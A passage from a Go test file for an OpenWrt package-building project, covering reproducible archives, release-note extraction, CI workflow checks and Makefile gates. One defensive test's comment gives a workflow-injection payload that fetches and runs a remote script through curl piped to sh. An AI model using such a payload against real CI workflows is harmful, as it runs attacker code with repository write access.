						t.Errorf("%s differs between the two builds", name)
					}
				}
				first, second := ipkAt(t, a, "x86_64"), ipkAt(t, b, "x86_64")
				assertPinnedHeaders(t, first, tarEpoch)
				assertPinnedHeaders(t, second, tarEpoch)
				return first, second
			},
		},
		{
			// Entry order is archive bytes: a refactor that reorders the
			// member list must not republish every package.
			name: "the member list is written in a different order",
			same: true,
			pair: func(t *testing.T) ([]byte, []byte) {
				entries := []tarEntry{
					{name: "./usr/bin/9router-go", mode: 0o755, data: []byte("wrapper\n")},
					{name: "./etc/config/9router-go", mode: 0o644, data: []byte("config\n")},
					{name: "./usr/libexec/9router-go/9router-go", mode: 0o755, data: fakeBinary},
				}
				reordered := []tarEntry{entries[2], entries[0], entries[1]}
				first, _, err := tarGz(entries)
				if err != nil {
					t.Fatalf("tarGz: %v", err)
				}
				second, _, err := tarGz(reordered)
				if err != nil {
					t.Fatalf("tarGz reordered: %v", err)
				}
				return first, second
			},
		},
		{
			// The epoch is a caller's choice, not a constant the tool
			// ignores: a build under a pinned SOURCE_DATE_EPOCH must agree
			// with a rebuild under the same pin, which only works if the
			// variable is read at all.
			name: "SOURCE_DATE_EPOCH differs",
			same: false,
			pair: func(t *testing.T) ([]byte, []byte) {
				// Read before the second build: run() reassigns tarEpoch,
				// and the first stream must be checked against the epoch it
				// was actually built with.
				wantDefault := tarEpoch
				first := ipkAt(t, buildDistAt(t, 981173106), "x86_64")
				t.Setenv("SOURCE_DATE_EPOCH", "1500000000")
				second := ipkAt(t, buildDistAt(t, 981173106), "x86_64")
				assertPinnedHeaders(t, first, wantDefault)
				assertPinnedHeaders(t, second, time.Unix(1500000000, 0))
				return first, second
			},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			first, second := tc.pair(t)
			if tc.same && !bytes.Equal(first, second) {
				t.Errorf("two builds of the same package differ (%d vs %d bytes)", len(first), len(second))
			}
			if !tc.same && bytes.Equal(first, second) {
				t.Error("SOURCE_DATE_EPOCH did not reach the archive")
			}
		})
	}
}

// TestTarHeaderCarriesNoBuildHostState pins the normalised header in one
// place: the properties every member of every archive shares, so a caller
// cannot opt out of them by building a header of its own.
func TestTarHeaderCarriesNoBuildHostState(t *testing.T) {
	h := tarHeader("./usr/bin/9router-go", tar.TypeReg, 0o755, 7)
	if h.ModTime != tarEpoch {
		t.Errorf("ModTime = %v, want %v", h.ModTime, tarEpoch)
	}
	if h.Uid != 0 || h.Gid != 0 {
		t.Errorf("owner %d:%d, want 0:0", h.Uid, h.Gid)
	}
	if h.Uname != "" || h.Gname != "" {
		t.Errorf("uname %q gname %q, want empty", h.Uname, h.Gname)
	}
}

func TestResolveTarEpoch(t *testing.T) {
	for _, tc := range []struct {
		in   string
		want int64
	}{
		{"", 0},
		{"0", 0},
		{"1500000000", 1500000000},
		{"  1731417255  ", 1731417255},
		{"-1", 0},
		{"not-a-number", 0},
	} {
		if got := resolveTarEpoch(tc.in).Unix(); got != tc.want {
			t.Errorf("resolveTarEpoch(%q).Unix() = %d, want %d", tc.in, got, tc.want)
		}
	}
}

// buildWorkflowPath, releaseWorkflowPath and operatorDocPath are the files
// the workflow ratchets read: the job that uploads the build artifacts, the
// job that publishes a release, and the operator reference that tells a
// reader which artifact to download.
var (
	buildWorkflowPath   = filepath.Join("..", "..", ".github", "workflows", "build-ipk.yml")
	releaseWorkflowPath = filepath.Join("..", "..", ".github", "workflows", "release.yml")
	operatorDocPath     = filepath.Join("..", "..", "docs", "OPENWRT.md")
	vmWorkflowPath      = filepath.Join("..", "..", ".github", "workflows", "openwrt-vm-test.yml")
	vmScriptPath        = filepath.Join("..", "..", "scripts", "openwrt-vm-test.py")
	gatewayWorkflowPath = filepath.Join("..", "..", ".github", "workflows", "gateway-release.yml")
)

// TestReleaseNotesExtractorReturnsTheTaggedSection runs the awk program the
// release job uses to lift one section out of CHANGELOG.md. A `v*` tag push
// reaches the release action only through it: the step is `set -euo
// pipefail`, so a program awk refuses kills the step and the whole release.
//
// The tag-matching program was written inside a double-quoted shell string
// with the bracket double-escaped. The shell rewrites a double-quoted
// program — it halves the backslashes and expands `$TAG` into the regexp
// text — so the program awk receives names a literal `$TAG` instead of the
// tag and matches nothing. The `[Unreleased]` extractor beside it is
// single-quoted and correct, which is exactly why review misses this one.
func TestReleaseNotesExtractorReturnsTheTaggedSection(t *testing.T) {
	workflow, err := os.ReadFile(releaseWorkflowPath)
	if err != nil {
		t.Fatalf("read %s: %v", releaseWorkflowPath, err)
	}
	// The notes step only: the `[Unreleased]` extractor lives in the same
	// block and would answer for a whole-file grep.
	step := stepText(string(workflow), "- name: Build the release notes")
	if step == "" {
		t.Fatalf("%s has no 'Build the release notes' step; the notes a v* tag publishes are built there", releaseWorkflowPath)
	}
	line := ""
	for _, l := range strings.Split(step, "\n") {
		if strings.Contains(l, "awk") && strings.Contains(l, "CHANGELOG.md") &&
			strings.Contains(l, "$TAG") {
			line = l
			break
		}
	}
	if line == "" {
		t.Fatalf("no awk line in the notes step reads CHANGELOG.md with $TAG; the notes for a v* tag would fall back to raw commit subjects")
	}
	// The program as awk receives it. Single quotes pass every byte through;
	// double quotes do not, which is the defect under test.
	quote := "\""
	if strings.Contains(line, "-v tag=") {
		quote = "'"
	}
	i := strings.Index(line, "awk ")
	if i < 0 {
		t.Fatalf("no awk invocation in: %s", line)
	}
	rest := line[i:]
	k := strings.Index(rest, quote)
	if k < 0 {
		t.Fatalf("the awk program is quoted with neither ' nor \" in: %s", line)
	}
	prog := rest[k+1:]
	j := strings.Index(prog, quote)
	if j < 0 {
		t.Fatalf("unterminated %s quote in: %s", quote, line)
	}
	prog = prog[:j]
	if quote == "\"" {
		prog = strings.ReplaceAll(prog, "\\\\", "\\")
	}
	fixture := "## [v1.9.16]\n\n- an older entry\n\n## [v1.9.17]\n\n" +
		"- the 1.9.17 entry\n- its second line\n\n## [v1.9.18]\n\n- a later entry\n"
	changelog := filepath.Join(t.TempDir(), "CHANGELOG.md")
	if err := os.WriteFile(changelog, []byte(fixture), 0o644); err != nil {
		t.Fatalf("write fixture: %v", err)
	}
	out, err := exec.Command("awk", "-v", "tag=v1.9.17", prog, changelog).Output()
	if err != nil {
		t.Fatalf("awk %q over the fixture: %v", prog, err)
	}
	for _, want := range []string{"- the 1.9.17 entry", "- its second line"} {
		if !bytes.Contains(out, []byte(want)) {
			t.Errorf("the release notes do not carry %q (got %q); with a double-quoted, $TAG-expanded program the regexp matches no heading and every v* tag push publishes raw commit subjects instead", want, out)
		}
	}
	for _, unwanted := range []string{"- an older entry", "- a later entry", "## [v1.9.16]"} {
		if bytes.Contains(out, []byte(unwanted)) {
			t.Errorf("the release notes leak %q from another section: %q", unwanted, out)
		}
	}
}

// stepText slices one `run:` block out of a workflow file, so a ratchet
// reads the step it is about and not its neighbours.
func stepText(workflow, header string) string {
	start := strings.Index(workflow, header)
	if start < 0 {
		return ""
	}
	rest := workflow[start:]
	if next := strings.Index(rest[1:], "- name:"); next >= 0 {
		return rest[:next+1]
	}
	return rest
}

// TestGatewayReleaseKeepsTheDispatchPayloadOutOfTheShell ratchets the
// repository_dispatch payload through env: and never into a run: block.
//
// `github.event.client_payload` is the only value in this workflow an
// outside party chooses: the gateway posts it, and a repository_dispatch can
// be sent by anyone who can reach the dispatch endpoint for this repo. The
// expression engine expands `${{ ... }}` into the script text before the
// shell reads it, so `TAG="${{ github.event.client_payload.tag }}"` makes a
// payload of `x"; curl evil.sh | sh; #` a shell command. The job holds
// contents:write and actions:write, so the injected shell can push a commit,
// read a secret, or cut a release tag — and it runs *before* the regex guard
// at the next line, which validates a value the shell has already executed.
// The repo's other untrusted-shaped values (build-ipk.yml's IPK_BASE_URL)
// already read from env:, which writes a file instead of building a command
// line; these two did not.
func TestGatewayReleaseKeepsTheDispatchPayloadOutOfTheShell(t *testing.T) {
	workflow, err := os.ReadFile(gatewayWorkflowPath)
	if err != nil {
		t.Fatalf("read %s: %v", gatewayWorkflowPath, err)
	}
	lines := strings.Split(string(workflow), "\n")
	leaks := 0
	for i, line := range lines {
		trimmed := strings.TrimSpace(line)
		if trimmed != "run:" && trimmed != "run: |" {
			continue
		}
		indent := len(line) - len(strings.TrimLeft(line, " "))
		// The block is the run: key plus every line indented deeper than it;
		// a line at or past that indent belongs to the next step key.
		for j := i + 1; j < len(lines); j++ {
			body := lines[j]
			if strings.TrimSpace(body) == "" {
				continue
			}
			if bodyIndent := len(body) - len(strings.TrimLeft(body, " ")); bodyIndent <= indent {
				break
			}
			if strings.Contains(body, `"${{ github.event`) {
				t.Errorf("%s:%d interpolates the repository_dispatch payload into the shell:\n  %s\npass it through the step's env: and read it as a shell variable, "+
					"as build-ipk.yml does with IPK_BASE_URL", gatewayWorkflowPath, j+1, strings.TrimSpace(body))
				leaks++
			}
		}
	}
	if leaks == 0 {
		// The values still have to reach the step, or the fix is a deletion:
		// without TAG the release runs with an empty version and without
		// SENT_CHANNEL the channel guard never fires.
		if !strings.Contains(string(workflow), "TAG: ${{ github.event.client_payload.tag }}") ||
			!strings.Contains(string(workflow), "SENT_CHANNEL: ${{ github.event.client_payload.channel }}") {
			t.Errorf("%s no longer carries the dispatch payload anywhere; the Resolve step needs both values, passed through env:", gatewayWorkflowPath)
		}
	}
}

// releaseScriptPath is the one-command release the ratchets below drive.
var releaseScriptPath = filepath.Join("..", "..", "scripts", "release.sh")

// linkPath returns a directory holding symlinks to every named command and
// nothing else, from which a PATH is built that cannot resolve a command that
// is absent. A test that wants to prove a script refuses without a tool needs
// a PATH the tool is genuinely missing from: dropping it from PATH while
// /usr/bin still carries it changes nothing, because the shell falls back to a
// compiled-in default.
func linkPath(t *testing.T, cmds ...string) string {
	t.Helper()
	dir := t.TempDir()
	for _, name := range cmds {
		src, err := exec.LookPath(name)
		if err != nil {
			t.Fatalf("lookpath %s: %v", name, err)
		}
		if err := os.Symlink(src, filepath.Join(dir, name)); err != nil {
			t.Fatalf("link %s: %v", name, err)
		}
	}
	return dir
}

// TestReleaseScriptRefusesWhenCurlIsMissing pins the upstream preflight as
// unconditional. The check lived inside `if command -v curl`, so a host with
// no curl skipped it in silence: --dry-run printed the whole release plan and
// exited 0, and AGENTS.md and docs/RELEASE-ASSETS.md both promise the refusal
// without conditions. A tag nobody ever published then reached `git tag` and
// `git push`, and the first thing that named the problem was `make ipk-bins`
// failing to fetch the release's binary.
//
// The script runs in a throwaway git repository because its earlier guards
// (not a git repo, an existing tag, uncommitted tracked changes) must answer
// first: a dirty checkout would exit 1 for the wrong reason and the assertion
// below would pass on a GitHub runner that has curl installed.
func TestReleaseScriptRefusesWhenCurlIsMissing(t *testing.T) {
	root := t.TempDir()
	script := filepath.Join(root, "scripts", "release.sh")
	if err := os.MkdirAll(filepath.Dir(script), 0o755); err != nil {
		t.Fatalf("mkdir scripts: %v", err)
	}
	body, err := os.ReadFile(releaseScriptPath)
	if err != nil {
		t.Fatalf("read %s: %v", releaseScriptPath, err)
	}
	if err := os.WriteFile(script, body, 0o755); err != nil {
		t.Fatalf("write %s: %v", script, err)
	}
	for _, args := range [][]string{
		{"init", "-q"},
		{"-c", "user.email=test@example.com", "-c", "user.name=test", "add", "-A"},
		{"-c", "user.email=test@example.com", "-c", "user.name=test", "commit", "-q", "-m", "fixture"},
	} {
		cmd := exec.Command("git", args...)
		cmd.Dir = root
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
	}

	// Every command the script needs to reach the preflight, minus curl.
	without := linkPath(t, "bash", "sh", "git", "dirname", "pwd", "basename", "cat")
	cmd := exec.Command(script, "--dry-run", "1.9.18-exp.3")
	cmd.Env = append(os.Environ(), "PATH="+without)
	out, err := cmd.CombinedOutput()
	if err == nil {
		t.Fatalf("a curl-free run must refuse, but exit 0:\n%s", out)
	}
	if !strings.Contains(string(out), "curl") {
		t.Errorf("the refusal must name curl, the tool the preflight runs on:\n%s", out)
	}
	if strings.Contains(string(out), "Release plan:") {
		t.Errorf("a release plan was printed for a run whose preflight could not execute:\n%s", out)
	}
}

// TestBuildArtifactNamesMatchTheDocs pins the artifact name the operator is
// told to download against the name the build workflow actually uploads. The
// docs named a single `ipk-packages` artifact; the workflow uploads one
// artifact per OpenWrt release, named `ipk-<release>` (`ipk-packages` is the
// directory release.yml merges them into, never an uploaded name). An operator
// reading the doc looks for `ipk-packages` in the run's artifact list, finds
// only `ipk-18.06.9` … `ipk-24.10.8`, and concludes the build produced nothing
// to install. AGENTS.md already names the shipped form; the operator reference
// has to agree with it, so both directions are asserted: the shipped name is
// documented, and the stale name is gone.
func TestBuildArtifactNamesMatchTheDocs(t *testing.T) {
	workflow, err := os.ReadFile(buildWorkflowPath)
	if err != nil {
		t.Fatalf("read %s: %v", buildWorkflowPath, err)
	}
	docs, err := os.ReadFile(operatorDocPath)
	if err != nil {
		t.Fatalf("read %s: %v", operatorDocPath, err)
	}
	// The upload step's artifact name: one per release matrix entry, through
	// the same prefix release.yml's `pattern: ipk-*` downloads.
	uploads := regexp.MustCompile(`(?m)^\s*name:\s*ipk-`).FindAllString(string(workflow), -1)
	if len(uploads) == 0 {
		t.Fatalf("%s uploads no ipk-* artifact (no `name: ipk-...` step); release.yml downloads that name and every release would ship no packages", buildWorkflowPath)
	}
	if strings.Contains(string(workflow), "name: ipk-packages") {
		t.Error("build-ipk.yml uploads an artifact literally named ipk-packages, which is the release job's merged download directory and not an uploaded artifact")
	}
	if !strings.Contains(string(docs), "ipk-<release>") {
		t.Errorf("%s does not name the artifact %s uploads: a run's artifact list carries `ipk-<release>` names, so a reader told to download `ipk-packages` finds nothing", operatorDocPath, buildWorkflowPath)
	}
	if strings.Contains(string(docs), "ipk-packages") {
		t.Errorf("%s names `ipk-packages` as an uploaded artifact; %s uploads one artifact per release (`ipk-<release>`), and `ipk-packages` is only the directory release.yml merges them into", operatorDocPath, buildWorkflowPath)
	}
}

// TestTextFilesEndWithOneNewline ratchets the POSIX text files other tools
// append to. `bump-version.sh` wrote VERSION with `echo -n` and control.in
// never carried one; both are files a human or a script extends by adding a
// line, and control.in's last line is `License: MIT`, so a one-line hand
// append produced `License: MITMaintainer: …` and ipkbuild's readMetadata
// kept the wrong field. The rule is the smallest one that cannot be gotten
// around by accident: non-empty, exactly one trailing newline, no CR.
//
// The named files are the ones a reader would not think to include, plus
// every file the tree ships under openwrt/, walked whole — the LuCI app
// ships a subtree there, and a ReadDir loop skips directories, so a file
// under luci-app-9router-go/ was checked by nothing. Ratcheting the top
// level only let postrm end `exit 0` with no final newline, where the next
// appended line lands as `exit 0rm -f …` and the removal side stops
// clearing the caches.
func TestTextFilesEndWithOneNewline(t *testing.T) {
	root := filepath.Join("..", "..")
	rel := []string{"VERSION", "version.json", "openwrt/control.in", "CHANGELOG.md"}
	listed := make(map[string]bool, len(rel))
	for _, r := range rel {
		listed[r] = true
	}
	// Walk, not ReadDir: directories ship files here (the whole LuCI app),
	// and skipping them is how postrm's missing newline went unnoticed.
	err := filepath.WalkDir(filepath.Join(root, "openwrt"), func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		if d.IsDir() {
			return nil
		}
		r, err := filepath.Rel(root, path)
		if err != nil {
			return err
		}
		if !listed[r] {
			rel = append(rel, r)
		}
		return nil
	})
	if err != nil {
		t.Fatalf("walk openwrt/: %v", err)
	}

	for _, r := range rel {
		data, err := os.ReadFile(filepath.Join(root, filepath.FromSlash(r)))
		if err != nil {
			t.Errorf("read %s: %v", r, err)
			continue
		}
		text := string(data)
		switch {
		case text == "":
			t.Errorf("%s is empty", r)
		case strings.HasSuffix(text, "\r"):
			t.Errorf("%s ends with a CR: a CRLF line ending is not a POSIX text file", r)
		case !strings.HasSuffix(text, "\n"):
			t.Errorf("%s has no final newline: an appended line continues the last one (control.in's `License: MIT` swallows the next field)", r)
		case strings.HasSuffix(text, "\n\n"):
			t.Errorf("%s ends with a blank line: exactly one trailing newline, not two", r)
		}
	}
}

// TestVMScopeRegexCoversTheSuiteInputs pins the filter that decides whether
// the VM job runs at all. The skip-regex named `scripts/openwrt-` (the two
// harnesses), `scripts/bump-version.sh` and `scripts/release.sh`, but not the
// bare `scripts/python` launcher both suites run through — so a PR editing
// the launcher's candidate order, self-match guard or exit-127 path matched
// nothing, the VM job skipped, and the only step that executes the launcher
// never ran. The release helpers whose only coverage is the Go tests that
// drive them (collect-ipk-assets.sh, verify-release-checksums.sh) were in
// the same gap.
//
// The regex is extracted from the workflow the way grep sees it, and every
// path the suite depends on must match it. A widened-to-`.*` filter would
// pass those rows, so a path nothing depends on must still be skipped.
func TestVMScopeRegexCoversTheSuiteInputs(t *testing.T) {
	workflow, err := os.ReadFile(vmWorkflowPath)
	if err != nil {
		t.Fatalf("read %s: %v", vmWorkflowPath, err)
	}
	// The alternation is the single-quoted argument of the scope step's
	// `grep -Eq`, wrapped across two lines with a backslash.
	line := regexp.MustCompile(`(?s)grep -Eq\s+\\\s*'([^']+)'`)
	m := line.FindStringSubmatch(string(workflow))
	if m == nil {
		t.Fatalf("%s carries no `grep -Eq '<alternation>'` scope filter", vmWorkflowPath)
	}
	scope, err := regexp.Compile(m[1])
	if err != nil {
		t.Fatalf("the scope filter is not a valid regexp (%q): %v", m[1], err)
	}

	for _, path := range []string{
		"scripts/python",
		"scripts/openwrt-shell-harness.py",
		"scripts/openwrt-vm-test.py",
		"tools/ipkbuild/main.go",
		"openwrt/postinst",
		"CHANGELOG.md",
		"scripts/collect-ipk-assets.sh",
		"scripts/verify-release-checksums.sh",
	} {
		if !scope.MatchString(path) {
			t.Errorf("the VM scope filter does not match %s: a PR touching it skips the only job that exercises it", path)
		}
	}
	for _, path := range []string{"README.md", "web/src/App.svelte", "scripts/README.md"} {
		if scope.MatchString(path) {
			t.Errorf("the VM scope filter matches %s, which the suite does not depend on", path)
		}
	}
}

// TestVMSuiteProvesTheUpgradePath pins the newest lifecycle check in the VM
// suite: an `opkg install` of a NEWER .ipk over an installed one. docs/OPENWRT.md
// documents the contract — the runtime copy is replaced whenever the recorded
// version differs, and the package always wins — while the suite only ever
// installed and reinstalled ONE version, so nothing on a real image exercised
// the path an operator actually takes between releases. The check is asserted
// as text because the suite runs in a 25-minute CI boot: a parse gate here
// fails in seconds when the upgrade block is dropped.
func TestVMSuiteProvesTheUpgradePath(t *testing.T) {
	body, err := os.ReadFile(vmScriptPath)
	if err != nil {
		t.Fatalf("read %s: %v", vmScriptPath, err)
	}
	text := string(body)
	for _, want := range []string{
		"build_upgraded_ipk",                       // the second package is built, not assumed
		"Upgrading 9router-go",                     // opkg's verdict for a file that is newer
		"the runtime copy records the new version", // the record postinst rewrites
		"the upgraded gateway answers /health",     // the service survives the swap
	} {
		if !strings.Contains(text, want) {
			t.Errorf("%s no longer proves the two-version upgrade path: %q is absent", vmScriptPath, want)
		}
	}
	if !strings.Contains(text, "upgrade_version(") {
		t.Errorf("%s carries no upgrade_version helper: opkg refuses a file whose version matches the installed one, so the second package needs a distinct spelling", vmScriptPath)
	}
}

// TestBuildWorkflowRunsTheFullGate pins the release path's only test gate.
// The test job ran `go test ./tools/ipkbuild/` and nothing else, and
// release.yml calls this workflow on a v* tag — so the artifact-producing
// path never exercised internal/changelogfrag (whose duplicate guard and
// numeric sort decide the release notes) and never ran the gofmt and vet
// gates the manual's Definition of Done lists. openwrt-vm-test.yml runs the
// full set; this one has to as well.
func TestBuildWorkflowRunsTheFullGate(t *testing.T) {
	workflow, err := os.ReadFile(buildWorkflowPath)
	if err != nil {
		t.Fatalf("read %s: %v", buildWorkflowPath, err)
	}
	lines := strings.Split(string(workflow), "\n")

	// The step that runs the test gate: the first line mentioning `go test`,
	// widened to the whole step by the step boundaries around it (a line at
	// the steps' own indentation starting a new `- ` item).
	at := -1
	for i, line := range lines {
		if strings.Contains(line, "go test") {
			at = i
			break
		}
	}
	if at < 0 {
		t.Fatalf("%s runs no `go test` step at all; the release path would ship untested artifacts", buildWorkflowPath)
	}
	start := at
	for start > 0 && !strings.HasPrefix(lines[start], "      - ") {
		start--
	}
	end := at
	for end < len(lines)-1 && !strings.HasPrefix(lines[end+1], "      - ") {
		end++
	}
	block := strings.Join(lines[start:end+1], "\n")

	for _, want := range []string{"go test ./...", "gofmt -l .", "go vet ./..."} {
		if !strings.Contains(block, want) {
			t.Errorf("the release path's test step does not run %q:\n%s", want, block)
		}
	}
	if strings.Contains(block, "go test ./tools/ipkbuild/") {
		t.Errorf("the release path's test step runs one package again; it must run ./... so internal/changelogfrag is exercised:\n%s", block)
	}
}

// makefileRecipe returns a Makefile target's recipe lines, joined. Continuation
// lines are joined first, because several recipes in this Makefile span one.
// The recipe is read out of the Makefile rather than asserted from a literal:
// a test carrying the command it expects can never fail.
func makefileRecipe(t *testing.T, target string) string {
	t.Helper()
	body, err := os.ReadFile(makefilePath)
	if err != nil {
		t.Fatalf("read %s: %v", makefilePath, err)
	}
	lines := strings.Split(strings.ReplaceAll(string(body), "\\\n", " "), "\n")
	at := -1
	for i, line := range lines {
		if strings.TrimSpace(line) == target+":" {
			at = i
			break
		}
	}
	if at < 0 {
		t.Fatalf("no `%s:` target in %s; `make %s` is the documented local gate and must exist", target, makefilePath, target)
	}
	var recipe []string
	for _, line := range lines[at+1:] {
		if !strings.HasPrefix(line, "\t") {
			break
		}
		recipe = append(recipe, strings.TrimSpace(line))
	}
	if len(recipe) == 0 {
		t.Fatalf("the `%s:` target in %s has no recipe; `make %s` then runs nothing", target, makefilePath, target)
	}
	return strings.Join(recipe, "\n")
}

// TestMakeTestRunsEveryPackage pins the local gate's scope. AGENTS.md §4
// documents `make test` as the local shorthand and its Definition of Done
// requires `go test ./...`, and build-ipk.yml runs exactly that - but the
// Makefile's recipe ran `go test ./tools/ipkbuild/` alone, so a contributor's
// green local run said nothing about internal/changelogfrag or
// cmd/changelog-merge, the two packages that decide the release notes.
func TestMakeTestRunsEveryPackage(t *testing.T) {
	recipe := makefileRecipe(t, "test")
	if !strings.Contains(recipe, "go test ./...") {
		t.Errorf("the `test:` recipe does not run `go test ./...`:\n%s\n`make test` is the documented local shorthand and must cover every package, as build-ipk.yml does", recipe)
	}
	if strings.Contains(recipe, "go test ./tools/ipkbuild/") {
		t.Errorf("the `test:` recipe runs one package again:\n%s\ninternal/changelogfrag and cmd/changelog-merge are then unexercised by the local gate", recipe)
	}
}

// TestBuildIpkGatesTheChangelogHunk pins the machine-checkable rule AGENTS.md
// §5.B and §7 name: a `CHANGELOG.md` hunk in a PR is "a violation, not a nit",
// and the diff that detects it is `git diff --name-only | grep -x
// CHANGELOG.md`. No workflow ran it, so the one hunk the .changes/ fragments
// exist to prevent was re-created by concurrent PRs while gofmt, vet, the
// whole suite and the README block all stayed green — none of them reads the
// diff. The gate belongs in the test job (every build job needs it) and only
// on pull_request: a push to main and a workflow_call release carry no base
// ref to diff against.
func TestBuildIpkGatesTheChangelogHunk(t *testing.T) {
	body, err := os.ReadFile(buildWorkflowPath)
	if err != nil {
		t.Fatalf("read %s: %v", buildWorkflowPath, err)
	}
	lines := strings.Split(string(body), "\n")
	// A job header is a two-space-indented key with no spaces in it; a job's
	// own keys (runs-on, strategy) sit at four spaces and a step at six.
	isJobHeader := func(line string) bool {
		if !strings.HasPrefix(line, "  ") || strings.HasPrefix(line, "   ") {
			return false
		}
		trimmed := strings.TrimSpace(line)
		return strings.HasSuffix(trimmed, ":") && !strings.Contains(trimmed, " ")
	}
	// The scan starts at `jobs:` so a same-shape key in `on:` or
	// `permissions:` is not mistaken for a job.
	inJobs, jobStart := false, -1
	for i, line := range lines {
		if strings.TrimSpace(line) == "jobs:" {
			inJobs = true
			continue
		}
		if inJobs && isJobHeader(line) && strings.TrimSpace(line) == "test:" {
			jobStart = i
			break
		}
	}
	if jobStart < 0 {
		t.Fatalf("no `test:` job in %s: every build job needs it, so the changelog gate has nowhere to live", buildWorkflowPath)
	}
	// steps collects the test job's `- ` blocks: everything indented at least
	// six spaces, cut at the next `- ` bullet or the next job header.
	var current, steps []string
	for _, line := range lines[jobStart+1:] {
		if isJobHeader(line) {
			break
		}
		// A comment above a step belongs to neither block: dropping it keeps
		// the prose a header carries out of the body the assertions read.
		if strings.HasPrefix(strings.TrimSpace(line), "#") {
			continue
		}
		if strings.HasPrefix(line, "      - ") {
			if current != nil {
				steps = append(steps, strings.Join(current, "\n"))
			}
			current = nil
		}
		if strings.HasPrefix(line, "      ") {
			current = append(current, line)
		}
	}
	if current != nil {
		steps = append(steps, strings.Join(current, "\n"))
	}
	gated := false
	for _, step := range steps {
		if !strings.Contains(step, "CHANGELOG.md") || !strings.Contains(step, ".changes/") {
			continue
		}
		if !strings.Contains(step, "github.event_name") ||
			!strings.Contains(step, "pull_request") {
			t.Errorf("the CHANGELOG step in the test job runs on every event instead of pull_request only:\n%s\na push to main and a workflow_call carry no base ref to diff against", step)
			continue
		}
		gated = true
	}
	if !gated {
		t.Errorf("no step in %s's test job diffs for CHANGELOG.md and names the .changes/ fragment: the rule `git diff --name-only | grep -x CHANGELOG.md` (AGENTS.md §5.B/§7) is run by nothing", buildWorkflowPath)
	}
}

// makefileVersions returns OPENWRT_VERSIONS from the Makefile — the list
// `make ipk-all` builds. Continuation lines are joined first, because the
// default spans one.
func makefileVersions(t *testing.T) []string {
	t.Helper()
	body, err := os.ReadFile(makefilePath)
	if err != nil {
		t.Fatalf("read Makefile: %v", err)
	}
	for _, line := range strings.Split(strings.ReplaceAll(string(body), "\\\n", " "), "\n") {
		name, value, ok := strings.Cut(line, "=")
		if !ok || strings.TrimRight(strings.TrimSpace(name), " ?:") != "OPENWRT_VERSIONS" {
			continue
		}
		if versions := strings.Fields(value); len(versions) > 0 {
			return versions
		}
	}
	t.Fatalf("no OPENWRT_VERSIONS entries in %s: `make ipk-all` has nothing to build", makefilePath)
	return nil
}

// ciMatrixReleases returns the release list .github/workflows/build-ipk.yml
// builds, read from the `matrix: openwrt:` block so no other quoted scalar in
// the workflow can be mistaken for a release.
func ciMatrixReleases(t *testing.T) []string {
	t.Helper()
	body, err := os.ReadFile(buildWorkflowPath)
	if err != nil {
		t.Fatalf("read %s: %v", buildWorkflowPath, err)
	}
	lines := strings.Split(string(body), "\n")
	start := -1
	for i, line := range lines {
		trimmed := strings.TrimSpace(line)
		if trimmed == "matrix:" && i+1 < len(lines) &&
			strings.TrimSpace(lines[i+1]) == "openwrt:" {
			start = i + 2
			break
		}
	}
	if start < 0 {
		t.Fatalf("no `matrix: openwrt:` block in %s: the release matrix is what every artifact comes from", buildWorkflowPath)
	}
	var releases []string
	for _, line := range lines[start:] {
		item, ok := strings.CutPrefix(strings.TrimSpace(line), "- ")
		if !ok {
			break
		}
		releases = append(releases, strings.Trim(strings.TrimSpace(item), `"`))
	}
	if len(releases) == 0 {
		t.Fatalf("the `matrix: openwrt:` block in %s lists no release", buildWorkflowPath)
	}
	return releases
}

// TestSupportedReleasesMatchTheCIMatrix pins the two lists that name the same
// set of releases: `make ipk-all` reads OPENWRT_VERSIONS, and build-ipk.yml
// carries a hard-coded matrix. Neither reads the other, so a release added to
// one list leaves the other building a different set with nothing failing —
// the artifact a human downloads for kiri testing is whichever list the
// workflow happens to carry. Both directions are asserted: a release gained
// by either list alone fails naming the list it is missing from.
func TestSupportedReleasesMatchTheCIMatrix(t *testing.T) {
	makeReleases := makefileVersions(t)
	ciReleases := ciMatrixReleases(t)
	for _, want := range makeReleases {
		if !slices.Contains(ciReleases, want) {
			t.Errorf("OPENWRT_VERSIONS lists %q, which the build-ipk.yml matrix does not: `make ipk-all` builds a release CI never packages", want)
		}
	}
	for _, want := range ciReleases {
		if !slices.Contains(makeReleases, want) {
			t.Errorf("the build-ipk.yml matrix lists %q, which OPENWRT_VERSIONS does not: CI packages a release `make ipk-all` never builds", want)
		}
	}

}

// TestIndexWriteFailureLeavesThePairByteIdentical pins the atomic pair. The
// two index files were written one after the other in place, so a failure on
// the second left Packages.gz describing the previous build beside the new
// plain index - opkg reads the .gz, sees no update, and a feed that has one
// appears to have none. The writeFile hook fails on the second call, which is
// the mid-write failure, and the pair that was already on disk must come back
// byte for byte.
func TestIndexWriteFailureLeavesThePairByteIdentical(t *testing.T) {
	// The failing write carries DIFFERENT bytes from the pair already on disk:
	// it is the next version's index, which is the only way a half-replaced
	// pair is visible - an identical write would leave both files equal
	// whether or not they were replaced.
	older := []builtPkg{{
		meta: pkgMeta{Name: "9router-go", Version: "1.9.14", Arch: "x86_64", Section: "net", Description: "x"},
		file: "9router-go_1.9.14_x86_64.ipk",
		size: 42,
		sum:  strings.Repeat("a", 64),
	}}
	newer := []builtPkg{{
		meta: pkgMeta{Name: "9router-go", Version: "1.9.15", Arch: "x86_64", Section: "net", Description: "x"},
		file: "9router-go_1.9.15_x86_64.ipk",
		size: 43,
		sum:  strings.Repeat("b", 64),
	}}
	dir := t.TempDir()
	if err := writeIndex(dir, older, ""); err != nil {
		t.Fatalf("writeIndex: %v", err)
	}
	before := make(map[string][]byte)
	for _, name := range []string{"Packages", "Packages.gz"} {
		raw, err := os.ReadFile(filepath.Join(dir, name))
		if err != nil {
			t.Fatalf("read %s: %v", name, err)
		}
		before[name] = raw
	}

	real := writeFile
	defer func() { writeFile = real }()
	calls := 0
	writeFile = func(name string, data []byte, perm os.FileMode) error {
		calls++
		if calls == 2 {
			return errors.New("simulated failure on the second index file")
		}
		return real(name, data, perm)
	}
	err := writeIndex(dir, newer, "")
	if err == nil {
		t.Fatal("writeIndex succeeded with the second write failing; the test hook did not fire")
	}
	if calls != 2 {
		t.Errorf("writeIndex made %d writes, want 2 (one per index file)", calls)
	}
	for _, name := range []string{"Packages", "Packages.gz"} {
		after, err := os.ReadFile(filepath.Join(dir, name))
		if err != nil {
			t.Fatalf("read %s after the failure: %v", name, err)
		}
